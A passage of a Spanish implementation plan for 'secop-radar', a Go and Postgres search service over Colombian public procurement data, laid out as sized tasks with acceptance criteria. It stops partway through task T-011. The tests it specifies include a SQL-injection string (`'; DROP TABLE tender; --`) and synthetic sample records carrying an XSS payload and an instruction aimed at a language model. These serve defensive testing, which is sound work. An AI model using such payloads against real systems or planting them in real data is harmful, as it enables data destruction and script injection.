---
artifact: implementation-plan
blueprint: docs/blueprint.md
status: ready
---

# Plan de implementación — secop-radar

Hitos, fechas, grafo de dependencias y orden de recorte en [README.md](README.md).

## Cómo ejecutar este archivo

1. **Una tarea por sesión de trabajo.** Leer [CONTRIBUTING.md](../../CONTRIBUTING.md), el bloque de la tarea y solo los archivos de "Leer primero".
2. **Entorno**, una vez por terminal, desde la raíz y en bash: `cp -n .env.example .env` (la primera vez) y `set -a; . ./.env; set +a`. Todos los comandos de este archivo suponen ese entorno.
3. **TDD** donde la tarea lo marca: escribir la prueba, verla fallar por el motivo esperado, implementar lo mínimo, refactorizar en verde.
4. **Implementar exactamente "Hecho cuando".** Nada de "Fuera de alcance". Una idea mejor va a [open-questions.md](../open-questions.md), no al código.
5. **Ejecutar "Verificar"**, leer la salida completa y el código de salida, y pegar la salida en la descripción del commit o de la PR. Sin esa evidencia la tarea no está hecha.
6. **Commit** con el formato de CONTRIBUTING.md (`T-0NN: <verbo> <objeto>`), marcar la casilla de la tarea aquí y parar.
7. **Dos correcciones fallidas sobre el mismo problema:** parar, anotar en open-questions.md qué se intentó y replantear la tarea.
8. **Nunca ampliar "Tocar solo".** Si hace falta otro archivo, se crea una tarea nueva.
9. **Tareas de medición** (marcadas *medición*): el resultado se publica aunque no alcance el objetivo; "Verificar" comprueba que la medición quedó registrada, no que el objetivo se cumplió. Un objetivo no cumplido abre la revisión que indica el ADR o el riesgo correspondiente.
10. **Orden:** por ID, salvo que [README.md](README.md) adelante una tarea (T-039 se adelanta al final del ciclo 3).

Tamaños: **S** ≤ 2 h · **M** 2-4 h · **L** 4-6 h (puede ocupar dos sesiones; se permite un commit intermedio si L1 y L2 quedan en verde) · **Manual** trabajo de etiquetado con tope de 12 h repartido en varias sesiones. Las rutas son relativas a la raíz del repositorio.

Por defecto, ninguna tarea toca `docs/prd.md`, `docs/architecture.md`, `docs/data-sources.md` ni `docs/adr/**` salvo que su bloque lo diga. Excepción general de cableado: cualquier tarea que añada un servicio, una ruta o una variable de entorno puede tocar `cmd/radar/main.go` (construcción y subcomandos), `internal/httpapi/server.go` (registro de rutas), `internal/platform/config.go` con su prueba y `.env.example`, solo para eso.

---

## M0 — Esqueleto (ciclo 1, semanas 1-2)

- [x] T-001 Arrancar el servicio
- [x] T-002 Base de datos y migraciones
- [ ] T-003 Cliente SODA y reglas de importación
- [x] T-004 Ingesta de procesos
- [x] T-005 Texto indexado y búsqueda léxica
- [x] T-006 Endpoint de búsqueda e interfaz
- [x] T-007 Contenedor, muestra y CI
- [ ] T-008 Despliegue de la instancia pública

---
### T-001 · Arrancar el servicio: configuración, salud, métricas y registros   tamaño:S  riesgo:BAJO
- **Implementa:** FR-26 (base) · **Decisión:** ADR-0001
- **Depende de:** —
- **Leer primero:** docs/architecture.md §3 y §9 · docs/quality-baseline.md §1 y §5
- **Tocar solo:** go.mod, go.sum, cmd/radar/main.go, internal/platform/config.go, internal/platform/config_test.go, internal/httpapi/server.go, internal/httpapi/server_test.go, .env.example
- **NO tocar:** docs/**, web/**, eval/**
- **Interfaces:**
  - *Produce:* `platform.Config{HTTPAddr string; DatabaseURL string; Deployment string /* "lab" | "demo" */; Snapshot *time.Time; LogLevel slog.Level}` · `platform.Load() (platform.Config, error)` · `httpapi.Deps{}` (vacío por ahora; cada tarea añade sus servicios) · `httpapi.NewServer(cfg platform.Config, deps httpapi.Deps) *http.Server`
- **Hecho cuando:**
  - [ ] `go.mod` declara la versión estable vigente de Go y `pgx/v5`, `prometheus/client_golang` y `google/uuid` con versión exacta (A-12).
  - [ ] `go run ./cmd/radar serve` arranca; `GET /healthz` responde 200 `{"status":"ok"}`; `GET /readyz` responde 200.
  - [ ] Dado `RADAR_DEPLOYMENT=prod`, cuando arranca, entonces termina con código 1 y un mensaje que nombra `RADAR_DEPLOYMENT` y los valores válidos.
  - [ ] Dado `RADAR_SNAPSHOT=2027-01-20T00:00:00Z`, entonces `Config.Snapshot` vale esa fecha; con un valor no RFC 3339, error que nombra la variable.
  - [ ] Cada petición escribe una línea JSON con `request_id`, `route`, `method`, `status`, `duration_ms`; la respuesta lleva `X-Request-Id`.
  - [ ] `GET /metrics` expone `http_requests_total{route,code}` y `http_request_duration_seconds{route}`.
  - [ ] Un subcomando desconocido imprime el uso y termina con código 2.
  - [ ] `.env.example` contiene `RADAR_DEPLOYMENT=lab`, `RADAR_HTTP_ADDR=:8080`, `RADAR_DATABASE_URL=postgres://radar:radar@localhost:54329/radar?sslmode=disable`, `RADAR_LOG_LEVEL=info`, `RADAR_SNAPSHOT=`.
- **Verificar:** `go vet ./... && go test -count=1 ./internal/platform/... ./internal/httpapi/...`
- **Fuera de alcance:** conexión a la base y `readyz` real (T-002); interfaz (T-006).
- **Riesgo → mitigación:** una variable mal escrita pasa inadvertida → `Load` rechaza valores inválidos y la prueba cubre cada variable.

---
### T-002 · Base de datos, migraciones y compose del laboratorio   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-1 (base) · **Decisión:** ADR-0002
- **Depende de:** T-001
- **Leer primero:** docs/architecture.md §6 · docs/adr/ADR-0002-postgresql-pgvector-como-unica-base.md
- **Tocar solo:** deploy/compose.yaml, migrations/embed.go, migrations/0001_init.sql, internal/platform/db.go, internal/platform/db_integration_test.go, internal/httpapi/server.go, cmd/radar/main.go, go.mod, go.sum
- **NO tocar:** internal/ingest/**, internal/search/**, web/**
- **Interfaces:**
  - *Consume:* `platform.Load`, `httpapi.NewServer`
  - *Produce:* `migrations.FS embed.FS` · `platform.OpenDB(ctx context.Context, url string) (*pgxpool.Pool, error)` · `platform.Migrate(ctx context.Context, pool *pgxpool.Pool) error` · subcomando `radar migrate`
- **Hecho cuando:**
  - [ ] `deploy/compose.yaml` define el servicio `db` con `pgvector/pgvector:pg17` fijada por digest, usuario y base `radar`, puerto `54329:5432` y `healthcheck` con `pg_isready`.
  - [ ] `0001_init.sql` crea `ingest_run(run_id uuid PK, dataset text, started_at, finished_at, status text CHECK (status IN ('running','succeeded','failed')), rows_seen int, rows_changed int, watermark timestamptz, failure_reason text)`, `buyer` y `tender` con las columnas del diagrama de architecture.md §6 y `row_hash bytea`, y las extensiones `vector` y `unaccent`.
  - [ ] `radar migrate` aplica las migraciones con goose embebido; ejecutarlo dos veces no cambia nada.
  - [ ] `GET /readyz` responde 503 con la base caída y 200 con la base disponible.
  - [ ] `db_pool_acquired_conns` y `db_pool_max_conns` aparecen en `/metrics`.
- **Verificar:** `docker compose -f deploy/compose.yaml up -d --wait db && go run ./cmd/radar migrate && go test -tags integration -count=1 ./internal/platform/...`
- **Fuera de alcance:** roles `radar_app` y `radar_ro` (T-031); tablas de otros módulos (cada tarea añade la suya).
- **Riesgo → mitigación:** choque con un PostgreSQL local → puerto 54329.

---
### T-003 · Cliente SODA con token, reintentos y gobernador; reglas de importación   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-1, FR-2 · **Decisión:** ADR-0001 (modularidad)
- **Depende de:** T-001
- **Leer primero:** docs/data-sources.md §1 y §5 · docs/architecture.md §5 (reglas de importación) y §10
- **Tocar solo:** internal/socrata/client.go, internal/socrata/client_test.go, internal/platform/config.go, internal/platform/config_test.go, internal/archtest/archtest_test.go, .env.example
- **NO tocar:** internal/ingest/**, migrations/**
- **Interfaces:**
  - *Produce:* `socrata.Options{BaseURL string; AppToken string; HTTP *http.Client; MaxConcurrent int}` · `socrata.New(o socrata.Options) *socrata.Client` · `socrata.Query{Dataset string; Select []string; Where string; Order string; PageSize int}` · `socrata.Page{Offset int; Rows []map[string]any}` · `(*Client).Pages(ctx context.Context, q socrata.Query) iter.Seq2[socrata.Page, error]` · `(*Client).Columns(ctx context.Context, dataset string) ([]string, error)` · campos de `platform.Config`: `SocrataBaseURL`, `SocrataAppToken`, `Datasets map[string]string` (claves `tenders`, `contracts`, `bids`, `suppliers`)
- **Hecho cuando:**
  - [ ] Token de aplicación solicitado en datos.gov.co y guardado en `.env` como `RADAR_SOCRATA_APP_TOKEN`; `.env` no aparece en `git status`.
  - [ ] Con token, cada petición lleva `X-App-Token`; sin token, funciona igual.
  - [ ] Ante 429 y 5xx reintenta 5 veces con espera exponencial y variación aleatoria; 60 s como máximo por página; nunca más de 4 peticiones simultáneas (`TestMaxConcurrency`).
  - [ ] Solo acepta el host de `RADAR_SOCRATA_BASE_URL` (`TestRejectsOtherHost`).
  - [ ] `Pages` pagina con `$limit`/`$offset` y termina con la primera página corta.
  - [ ] `.env.example` añade `RADAR_SOCRATA_BASE_URL=https://www.datos.gov.co`, `RADAR_SOCRATA_APP_TOKEN=` y `RADAR_DATASET_TENDERS=p6dx-8zbt`, `RADAR_DATASET_CONTRACTS=jbjy-vk9h`, `RADAR_DATASET_BIDS=hgi6-6wh3`, `RADAR_DATASET_SUPPLIERS=qmzu-gj57`.
  - [ ] `internal/archtest` comprueba con `go list -deps -json ./...` las cinco reglas de importación de architecture.md §5, que solo `internal/socrata`, `internal/embed`, `internal/llm`, `internal/httpapi` y `internal/mcpserver` importan `net/http`, y que `time.Now` no aparece fuera de `internal/platform` y de archivos `_test.go`.
- **Verificar:** `go test -count=1 ./internal/socrata/... ./internal/platform/... ./internal/archtest/...`
- **Fuera de alcance:** mapeo de filas a dominio (T-004); metadatos de esquema para FR-5 (los usa T-016).
- **Riesgo → mitigación:** saturar la fuente (TH-27) → gobernador de 4 y espera ante 429.

---
### T-004 · Ingesta de procesos con columnas no personales y archivos crudos   tamaño:L  riesgo:ALTO  TDD
- **Implementa:** FR-1, FR-2 · **Decisión:** ADR-0004 (AD-3)
- **Depende de:** T-002, T-003
- **Leer primero:** docs/data-sources.md §2, §4 y §5 · docs/adr/ADR-0004-privacidad-por-construccion.md · docs/architecture.md §6 (idempotencia)
- **Tocar solo:** internal/ingest/allowlist.go, internal/ingest/privacy.go, internal/ingest/tenders.go, internal/ingest/rawfile.go, internal/ingest/ingest_test.go, internal/ingest/tenders_integration_test.go, internal/catalog/tender.go, testdata/socrata/tenders_page.json, cmd/radar/main.go, internal/platform/config.go, .env.example
- **NO tocar:** internal/socrata/** (salvo leer), migrations/0001_init.sql
- **Interfaces:**
  - *Consume:* `socrata.Client.Pages`, `platform.OpenDB`
  - *Produce:* `ingest.Dataset` con `ingest.DatasetTenders`, `ingest.DatasetContracts`, `ingest.DatasetBids`, `ingest.DatasetSuppliers` · `ingest.Allowlist(d ingest.Dataset) []string` · `ingest.ScrubText(s string) string` · `ingest.Deps{Socrata *socrata.Client; Catalog *catalog.Store; RawDir string; Config platform.Config}` · `ingest.Options{Dataset ingest.Dataset; Since time.Time; FromRaw string}` · `ingest.Report{RunID uuid.UUID; RowsSeen int; RowsChanged int; Status string; FailureReason string}` · `ingest.Run(ctx context.Context, d ingest.Deps, o ingest.Options) (ingest.Report, error)` · `catalog.Tender` (campos del diagrama) · `catalog.NewStore(pool *pgxpool.Pool) *catalog.Store` · `(*Store).UpsertTenders(ctx context.Context, ts []catalog.Tender) (catalog.UpsertStats, error)` · `catalog.UpsertStats{Inserted, Updated, Unchanged int}`
- **Hecho cuando:**
  - [ ] `Allowlist(DatasetTenders)` es la lista de data-sources.md §4 para `p6dx-8zbt` **sin** las dos columnas con asterisco (llegan en T-013); `TestAllowlist` compara con una copia literal de §4 y exige subconjunto.
  - [ ] `ScrubText("objeto ... C.C. 1.012.345.678 ...")` devuelve el texto con `[DOC]`; prueba de propiedad: `ScrubText(ScrubText(s)) == ScrubText(s)`.
  - [ ] `radar ingest --dataset tenders --since <fecha>` pagina con `$where` sobre `fecha_de_ultima_publicaci` y `$order=id_del_proceso`, toma un candado consultivo por conjunto y escribe `ingest_run`.
  - [ ] Cada página se transforma en memoria y se escribe como `$RADAR_RAW_DIR/tenders/<run_id>/<offset>.ndjson.gz` ya transformada.
  - [ ] Dada la misma página ingerida dos veces, entonces el número de filas de `tender` no cambia y la segunda ejecución reporta `rows_changed = 0` (upsert solo si cambia `row_hash`).
  - [ ] `radar ingest --dataset tenders --from-raw <dir>` reconstruye las tablas desde archivos crudos sin llamar a la API.
  - [ ] `.env.example` añade `RADAR_RAW_DIR=./data/raw`.
- **Verificar:** `go test -count=1 ./internal/ingest/... && go test -tags integration -count=1 ./internal/ingest/... ./internal/catalog/...`
- **Fuera de alcance:** proveedor adjudicado y seudonimización (T-013); contratos (T-009, T-014); detector de FR-5 (T-016).
- **Riesgo → mitigación:** un número de documento en texto libre llega al disco → `ScrubText` corre antes de escribir el archivo crudo; prueba con la página grabada.

---
### T-005 · Texto indexado y búsqueda léxica de procesos abiertos   tamaño:L  riesgo:MEDIO
- **Implementa:** FR-6, FR-8 (variante `fts`) · **Decisión:** ADR-0002, ADR-0007 (reloj)
- **Depende de:** T-004
- **Leer primero:** docs/architecture.md §6 (texto único) y §8 · docs/prd.md (glosario: proceso abierto)
- **Tocar solo:** migrations/0002_indexed_text.sql, internal/platform/clock.go, internal/search/text.go, internal/search/text_test.go, internal/search/variant.go, internal/search/service.go, internal/search/indexer.go, internal/search/fts.go, internal/search/fts_integration_test.go, cmd/radar/main.go
- **NO tocar:** internal/httpapi/**, internal/ingest/**
- **Interfaces:**
  - *Produce:* `platform.Clock` interfaz `{ Now() time.Time }` · `platform.NewClock(snapshot *time.Time) platform.Clock` · `search.NormalizeText(s string) string` · `search.TextID(normalized string) []byte` (SHA-256) · `search.Variant` con `search.VariantFTS` · `search.ParseVariant(s string) (search.Variant, error)` · `search.ErrInvalidVariant` · `search.Corpus` con `search.CorpusTenders`, `search.CorpusContracts` · `search.Filters{Department string; Method string; UNSPSC string; ValueMin, ValueMax *float64; DueBefore *time.Time}` · `search.Request{Corpus search.Corpus; Query string; Filters search.Filters; Variant search.Variant; Limit int; Cursor string}` · `search.Hit{DocKind, DocID, TextID string; Score float64; Ranks map[string]int}` · `search.Response{Hits []search.Hit; Variant search.Variant; Degraded bool; NextCursor string}` · `search.NewService(pool *pgxpool.Pool, clock platform.Clock) *search.Service` · `(*Service).Search(ctx context.Context, r search.Request) (search.Response, error)` · `search.NewIndexer(pool *pgxpool.Pool) *search.Indexer` · `(*Indexer).Sync(ctx context.Context) (int, error)`
- **Hecho cuando:**
  - [ ] `0002` crea `f_unaccent(text)` `IMMUTABLE`, `indexed_text(text_id bytea PK, body text, tsv tsvector GENERATED ALWAYS AS (to_tsvector('spanish', f_unaccent(body))) STORED)` con índice GIN, y `document_text(doc_kind text, doc_id text, text_id bytea, PRIMARY KEY (doc_kind, doc_id))`.
  - [ ] `NormalizeText` pasa a minúsculas, colapsa espacios y signos repetidos; propiedad: idempotente.
  - [ ] `Indexer.Sync` (subcomando `radar index`) inserta título más descripción de cada proceso en `indexed_text` una sola vez por `text_id` y lo enlaza en `document_text`.
  - [ ] Dada la consulta "suministro de papelería" con departamento, entonces solo hay procesos con `bids_due_at > clock.Now()` de ese departamento (FR-6).
  - [ ] Con `RADAR_SNAPSHOT` definido, "abierto" se calcula respecto a esa fecha.
  - [ ] `TestInjectionPayloadsAreLiterals`: `'; DROP TABLE tender; --` se trata como texto y la tabla sigue existiendo.
  - [ ] Textos idénticos en varios procesos se indexan una vez y los resultados agrupan los documentos que lo comparten (caso de borde del PRD).
- **Verificar:** `go test -count=1 ./internal/search/... ./internal/platform/... && go test -tags integration -count=1 ./internal/search/...`
- **Fuera de alcance:** variante semántica (T-011); contratos (T-011).
- **Riesgo → mitigación:** `unaccent` no es inmutable y la columna generada falla → función envoltorio `IMMUTABLE` con el diccionario calificado por esquema.

---
### T-006 · Endpoint de búsqueda, sobre de error, OpenAPI e interfaz mínima   tamaño:L  riesgo:MEDIO
- **Implementa:** FR-4, FR-6, FR-7 · **Decisión:** ADR-0001
- **Depende de:** T-005
- **Leer primero:** docs/architecture.md §7 · docs/security-baseline.md TH-08 y TH-12
- **Tocar solo:** internal/httpapi/tenders.go, internal/httpapi/errors.go, internal/httpapi/static.go, internal/httpapi/tenders_test.go, internal/httpapi/errors_test.go, internal/httpapi/openapi_test.go, api/openapi.yaml, web/package.json, web/pnpm-lock.yaml, web/vite.config.ts, web/tsconfig.json, web/eslint.config.js, web/index.html, web/src/main.tsx, web/src/App.tsx, web/src/api.ts, web/src/i18n/es.ts, go.mod, go.sum
- **NO tocar:** internal/search/** (salvo leer), deploy/**
- **Interfaces:**
  - *Consume:* `search.Service.Search`, `search.ParseVariant`
  - *Produce:* `httpapi.WriteError(w http.ResponseWriter, r *http.Request, err error)` · objeto `source{attribution, license, updated_at}` en toda respuesta con datos · `GET /v1/tenders` · `api/openapi.yaml` 3.1 con `/v1/tenders`, `/healthz`, `/readyz`, el sobre de error y sus códigos
- **Hecho cuando:**
  - [ ] Cada resultado trae título, entidad, valor base, fecha de cierre, modalidad y enlace oficial (FR-7), más `variant` y `degraded` en la respuesta.
  - [ ] `source.updated_at` es la marca de agua de la última `ingest_run` exitosa de `tenders`; sin ejecuciones, `"sin datos"` (FR-4).
  - [ ] `q` vacío → 400 `INVALID_ARGUMENT` con `details.field = "q"`; `q` de más de 500 caracteres → 400; `variant=xyz` → 400 con la lista de variantes válidas.
  - [ ] `TestInternalErrorHasNoDetail`: un error interno devuelve `INTERNAL` sin SQL, rutas ni versiones.
  - [ ] `TestOpenAPIConformance` valida cada respuesta de las pruebas contra `api/openapi.yaml` con `kin-openapi`.
  - [ ] La interfaz (React, Vite, TypeScript estricto, pnpm con `onlyBuiltDependencies` vacío) muestra un buscador y la lista de resultados como nodos de texto, el pie con atribución y fecha; ESLint con `react/no-danger: error`; `pnpm --dir web build` produce `web/dist`, que el binario sirve con `embed.FS` en `/`.
- **Verificar:** `go test -count=1 ./internal/httpapi/... && pnpm --dir web install --frozen-lockfile && pnpm --dir web lint && pnpm --dir web typecheck && pnpm --dir web build`
- **Fuera de alcance:** filtros en la interfaz más allá de departamento; perfiles (T-022).
- **Riesgo → mitigación:** el binario se compila sin `web/dist` → `static.go` sirve una página con el mensaje "interfaz no compilada" y la prueba lo cubre.

---
### T-007 · Contenedor, muestra de datos, prueba de humo y CI   tamaño:L  riesgo:MEDIO
- **Implementa:** FR-26 · **Decisión:** ADR-0001, ADR-0007 (CI)
- **Depende de:** T-006
- **Leer primero:** docs/quality-baseline.md §3 y §10 · docs/testing-strategy.md §4 y §5 · docs/security-baseline.md §7
- **Tocar solo:** deploy/Dockerfile, deploy/compose.yaml, testdata/sample/tenders.ndjson.gz, testdata/sample/README.md, scripts/smoke.sh, scripts/check-pinned-actions.sh, scripts/check-pinned-images.sh, .github/workflows/ci.yml, .github/dependabot.yml, .golangci.yml, .testcoverage.yml, go.mod, go.sum
- **NO tocar:** internal/** (salvo leer), web/src/**
- **Hecho cuando:**
  - [ ] `deploy/Dockerfile` en varias etapas (pnpm build → go build con `CGO_ENABLED=1` → imagen final con glibc, usuario no root, `HEALTHCHECK` a `/healthz`), imágenes base fijadas por digest.
  - [ ] `deploy/compose.yaml` añade `app` (construido desde el Dockerfile, puerto 8080) y `seed` (ejecuta `radar migrate`, `radar ingest --dataset tenders --from-raw /sample` y `radar index`); sin credenciales de terceros.
  - [ ] `testdata/sample/tenders.ndjson.gz` tiene unos 2.000 procesos transformados (la mitad abiertos respecto a la fecha fija de la muestra, que el servicio `app` recibe como `RADAR_SNAPSHOT`; `seed` no la recibe porque la ingesta se niega a correr con el reloj fijo) y tres registros sintéticos marcados `synthetic: true` (una etiqueta `<img src=x onerror=alert(1)>` en el título, una instrucción dirigida a un modelo en la descripción, un texto de 5.000 caracteres); `testdata/sample/README.md` declara CC BY-SA 4.0 y la atribución.
  - [ ] `scripts/smoke.sh <url>` comprueba `/healthz`, `/readyz`, una búsqueda con resultados y la presencia de `source`; sale con código distinto de cero ante cualquier fallo.
  - [ ] `.github/workflows/ci.yml` con los trabajos `lint`, `unit`, `integration`, `contract`, `smoke` y `security` de quality-baseline.md §3; acciones fijadas por SHA; `permissions: contents: read`; sin `pull_request_target`.
  - [ ] `scripts/check-pinned-actions.sh` falla si una línea `uses:` no termina en un SHA de 40 caracteres; `scripts/check-pinned-images.sh` falla si una imagen no lleva `@sha256:`.
  - [ ] `.github/dependabot.yml` semanal para `gomod`, `npm` (`/web`), `uv` (`/eval`), `github-actions` y `docker`.
  - [ ] `.golangci.yml` y `.testcoverage.yml` con las reglas y umbrales de quality-baseline.md §1 y testing-strategy.md §2; `govulncheck` y `go-test-coverage` como directivas `tool` en `go.mod`.
- **Verificar:** `docker compose -f deploy/compose.yaml up -d --wait --build && scripts/smoke.sh http://localhost:8080 && scripts/check-pinned-actions.sh .github/workflows && scripts/check-pinned-images.sh deploy/compose.yaml deploy/Dockerfile`
- **Fuera de alcance:** trabajos `e2e` y `eval-gate` (T-022, T-026); despliegue (T-008).
- **Riesgo → mitigación:** la muestra contiene datos personales → se genera con la ingesta (ya transformada) y solo con procesos; TH-34 cubierto por `gitleaks`.

---
### T-008 · Despliegue de la instancia pública y actualización diaria programada   tamaño:L  riesgo:ALTO
- **Implementa:** FR-1, FR-26 · **Decisión:** ADR-0002; resuelve Q-2 y A-4
- **Depende de:** T-007
- **Leer primero:** docs/architecture.md §3 (dos despliegues) y §9 (alojamiento) · docs/quality-baseline.md §4 y §7 · docs/open-questions.md Q-2
- **Tocar solo:** .github/workflows/deploy.yml, .github/workflows/ingest-demo.yml, .github/workflows/probe.yml, scripts/probe.sh, docs/measurements/T-008-alojamiento.md, docs/open-questions.md
- **NO tocar:** internal/**, deploy/Dockerfile
- **Hecho cuando:**
  - [ ] `docs/measurements/T-008-alojamiento.md` registra, con fecha y URL de la página de precios, si la plataforma candidata permite escalar a cero sin pago mínimo (A-4 verdadero o falso) y la plataforma elegida; Q-2 se cierra con la respuesta.
  - [ ] Proyecto de Neon creado; `RADAR_DEMO_DATABASE_URL` y las credenciales de la plataforma guardadas como secretos del entorno protegido `demo` en GitHub.
  - [ ] `deploy.yml`: en push a `main` con CI en verde, construye la imagen, la etiqueta con el SHA, ejecuta `radar migrate` contra la base pública, despliega con una instancia como máximo y corre `scripts/smoke.sh "$RADAR_DEMO_URL"`; si falla, vuelve a desplegar la imagen anterior.
  - [ ] `ingest-demo.yml`: diario (`schedule`) y manual (`workflow_dispatch`), ejecuta `radar ingest --dataset tenders` y `radar index` contra la base pública.
  - [ ] `probe.yml`: cada 6 horas ejecuta `scripts/probe.sh "$RADAR_DEMO_URL"` (búsqueda y `/v1/meta` cuando exista; frescura < 36 h).
  - [ ] Una búsqueda en la URL pública devuelve procesos abiertos con `source`, y la petición aparece en los registros de la plataforma con su `request_id`.
- **Verificar:** `scripts/smoke.sh "$RADAR_DEMO_URL" && grep -q 'A-4:' docs/measurements/T-008-alojamiento.md`
- **Fuera de alcance:** porción completa con contratos (T-015); dominio propio.
- **Riesgo → mitigación:** la plataforma factura (R-5) → máximo una instancia, alerta de facturación, revisión mensual; si A-4 es falso, se elige otra plataforma que ejecute contenedores antes de cerrar la tarea.

*Punto de control M0: la historia US-1 funciona de punta a punta con búsqueda léxica en la URL pública.*

---

## M1 — Riesgo principal: escala y cuantización (ciclo 1, semanas 3-4)

- [x] T-009 Sonda de la API y textos de contratos
- [ ] T-010 Adaptadores de embeddings
- [x] T-011 Vectores cuantizados y búsqueda semántica
- [ ] T-012 Arnés y recall sobre 100.000 textos

---
### T-009 · Sonda de la API y carga de los textos de contratos   tamaño:L  riesgo:ALTO  *medición*
- **Implementa:** FR-1; mide A-5 y A-6
- **Depende de:** T-005
- **Leer primero:** docs/data-sources.md §2 y §5 · docs/prd.md (A-5, A-6)
- **Tocar solo:** internal/ingest/contract_texts.go, internal/ingest/contract_texts_test.go, cmd/radar/main.go, docs/measurements/T-009-api.md
- **NO tocar:** internal/catalog/** (no se crea `contract` todavía), migrations/**
- **Interfaces:**
  - *Consume:* `socrata.Client.Pages`, `ingest.ScrubText`, `search.NormalizeText`, `search.TextID`
  - *Produce:* subcomando `radar ingest --dataset contracts --texts-only`
- **Hecho cuando:**
  - [ ] El modo `--texts-only` pide solo `id_contrato`, `objeto_del_contrato`, `descripcion_del_proceso` y `ultima_actualizacion`, aplica `ScrubText` y escribe en `indexed_text` y `document_text` (`doc_kind = 'contract'`); no escribe archivos crudos.
  - [ ] Pide páginas de 50.000 filas y registra si la API devuelve 50.000 (A-5).
  - [ ] Carga los 5,7 M de textos y registra filas por segundo sostenidas y duración total (A-6: verdadero si > 200 filas/s).
  - [ ] Registra la distribución de longitudes del objeto (caracteres y palabras: p10, p50, p90, p99).
  - [ ] `docs/measurements/T-009-api.md` tiene fecha, cifras y las líneas `A-5: verdadero|falso` y `A-6: verdadero|falso`; si A-6 es falso, abre una entrada en open-questions.md con la exportación CSV como alternativa.
- **Verificar:** `go test -count=1 ./internal/ingest/ -run TestContractTexts && grep -q 'A-5:' docs/measurements/T-009-api.md && grep -q 'A-6:' docs/measurements/T-009-api.md`
- **Fuera de alcance:** columnas de proveedor y valores de contratos (T-014).
- **Riesgo → mitigación:** la descarga dura más que una sesión → reanudable por marca de agua de `ultima_actualizacion`.

---
### T-010 · Adaptadores de embeddings y prueba de rendimiento y equivalencia   tamaño:L  riesgo:ALTO  *medición*
- **Implementa:** FR-8 (base); mide A-2 y A-3 · **Decisión:** ADR-0003; resuelve Q-10
- **Depende de:** T-002
- **Leer primero:** docs/adr/ADR-0003-embeddings-y-cuantizacion.md · docs/architecture.md §9 (embeddings) y §10
- **Tocar solo:** internal/embed/embedder.go, internal/embed/tei.go, internal/embed/workersai.go, internal/embed/embed_test.go, deploy/compose.yaml, cmd/radar/main.go, internal/platform/config.go, .env.example, docs/measurements/T-010-embeddings.md
- **NO tocar:** internal/search/**
- **Interfaces:**
  - *Produce:* `embed.InputKind` con `embed.KindQuery`, `embed.KindDocument` · `embed.Usage{Tokens int; CostUSD float64}` · `embed.Embedder` interfaz `{ Embed(ctx context.Context, texts []string, kind embed.InputKind) ([][]float32, embed.Usage, error); Model() string }` · `embed.NewTEI(baseURL string, hc *http.Client) embed.Embedder` · `embed.NewWorkersAI(accountID, apiToken, model string, hc *http.Client) embed.Embedder` · `embed.ErrUnavailable`
- **Hecho cuando:**
  - [ ] `KindQuery` antepone la instrucción de tarea de la ficha del modelo; `KindDocument` no; ambos adaptadores lo hacen igual (prueba con `httptest`).
  - [ ] Tiempo máximo de 5 s por llamada de consulta; los adaptadores nunca registran cabeceras ni cuerpos (`TestEmbedderNeverLogsToken`).
  - [ ] `deploy/compose.yaml` añade el servicio `tei` en el perfil `gpu` (Text Embeddings Inference, imagen por digest, modelo `Qwen/Qwen3-Embedding-0.6B`, puerto 8081).
  - [ ] `radar embed bench --n 20000` vectoriza textos de `indexed_text` en local y registra textos por segundo (A-2: verdadero si ≥ 200).
  - [ ] `radar embed bench --compare 200` vectoriza 200 textos con ambos proveedores y registra la similitud coseno media (A-3: verdadero si ≥ 0,99).
  - [ ] `.env.example` añade `RADAR_EMBED_PROVIDER=none`, `RADAR_TEI_URL=http://localhost:8081`, `RADAR_CF_ACCOUNT_ID=`, `RADAR_CF_API_TOKEN=`, `RADAR_EMBED_MODEL=@cf/qwen/qwen3-embedding-0.6b`.
  - [ ] `docs/measurements/T-010-embeddings.md` con fecha, hardware, cifras y las líneas `A-2:` y `A-3:`; si A-3 es falso, nota que dispara la revisión de ADR-0003.
- **Verificar:** `go test -count=1 ./internal/embed/... && grep -q 'A-2:' docs/measurements/T-010-embeddings.md && grep -q 'A-3:' docs/measurements/T-010-embeddings.md`
- **Fuera de alcance:** cuantización y almacenamiento (T-011); reordenador (T-018).
- **Riesgo → mitigación:** TEI no sirve el modelo en la GPU del laboratorio (Q-10) → cualquier servidor compatible con `/v1/embeddings` sustituye a TEI cambiando `RADAR_TEI_URL`.

---
### T-011 · Vectores cuantizados, trabajo de embeddings y búsqueda semántica de contratos   tamaño:L  riesgo:ALTO
- **Implementa:** FR-8 (variante `dense`) · **Decisión:** ADR-0003, ADR-0002; confirma A-12 (pgvector)
- **Depende de:** T-009, T-010
- **Leer primero:** docs/adr/ADR-0003-embeddings-y-cuantizacion.md · docs/architecture.md §6 (dimensionamiento) y §8
- **Tocar solo:** migrations/0003_vectors.sql, internal/embed/quantize.go, internal/embed/quantize_test.go, internal/search/service.go, internal/search/embedjob.go, internal/search/dense.go, internal/search/dense_integration_test.go, internal/search/variant.go, internal/httpapi/contracts.go, internal/httpapi/contracts_test.go, api/openapi.yaml, cmd/radar/main.go, docs/measurements/T-011-textos.md
- **NO tocar:** internal/ingest/**, web/**
- **Interfaces:**
  - *Consume:* `embed.Embedder`, `search.Service`
  - *Produce:* `embed.Binarize(v []float32) []byte` · `embed.Truncate(v []float32, dims int) []float32` · `search.VariantDense`, `search.VariantDenseBinOnly`, `search.VariantDenseHalfHNSW` (las dos últimas solo con `RADAR_DEPLOYMENT=lab`) · `search.NewService` pasa a `search.NewService(pool *pgxpool.Pool, emb embed.Embedder, clock platform.Clock) *search.Service` (`emb` puede ser nil) · `(*search.Indexer).EmbedMissing(ctx context.Context, emb embed.Embedder, batch int, dumpFull string) (int, error)` · `GET /v1/contracts?q=&variant=` · cada `Hit` incluye `text_id` en hexadecimal
- **Hecho cuando:**
  - [ ] `0003` añade a `indexed_text` `emb_bin bit(1024)`, `emb_half halfvec(256)`, `model text` e índice HNSW `bit_hamming_ops` sobre `emb_bin`; aplica en la versión fijada de pgvector (A-12 confirmado en `docs/measurements/T-011-textos.md`).
  - [ ] Propiedades: `len(Binarize(v)) == 128` para `len(v) == 1024`; `Truncate(v, 256)` tiene norma 1 ± 1e-5; `Truncate(Truncate(v,256),256) == Truncate(v,256)`.
  - [ ] `radar embed --provider tei --batch 256` vectoriza los textos sin vector y es reanudable; `--dump-full <ruta>` escribe además los vectores completos en media precisión fuera del repositorio.
